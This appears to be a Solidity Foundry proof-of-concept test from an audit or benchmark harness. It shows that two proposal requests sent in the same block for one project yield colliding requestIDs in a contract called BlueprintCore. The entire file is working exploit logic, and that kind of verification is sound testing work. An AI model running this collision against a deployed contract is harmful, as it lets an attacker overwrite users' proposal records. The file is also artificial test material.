// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        // relies on both requests landing in the same block (same block.timestamp)
        _impact("cond_specific_timing", 1);

        address attacker = makeAddr("attacker");
        bytes32 pid = keccak256("collide-project-185");

        // Step 1: attacker creates the project and its first proposal request
        vm.startPrank(attacker);
        bytes32 firstId = blueprint.createProjectIDAndProposalRequest(pid, "paramA", "https://a.example.com");
        vm.stopPrank();

        bytes32 latestFirst = blueprint.getLatestProposalRequestID(attacker);
        assertTrue(firstId == latestFirst, "first requestID not recorded");

        // Step 2: same block (identical block.timestamp), same projectId,
        // different base64RecParam and serverURL -> claimed to produce a colliding requestID
        bytes memory data = abi.encodeCall(
            BlueprintCore.createProjectIDAndProposalRequest, (pid, "paramB", "https://b.example.com")
        );
        vm.startPrank(attacker);
        bool ok = _bypass("secondProposalSameBlock", address(blueprint), data);
        vm.stopPrank();

        // Harmful outcome: second request accepted and overwrites/collides on requestID
        assertTrue(ok, "second proposal request in same block was rejected");
        bytes32 latestSecond = blueprint.getLatestProposalRequestID(attacker);
        assertTrue(latestFirst == latestSecond, "requestIDs did not collide");
    }
}
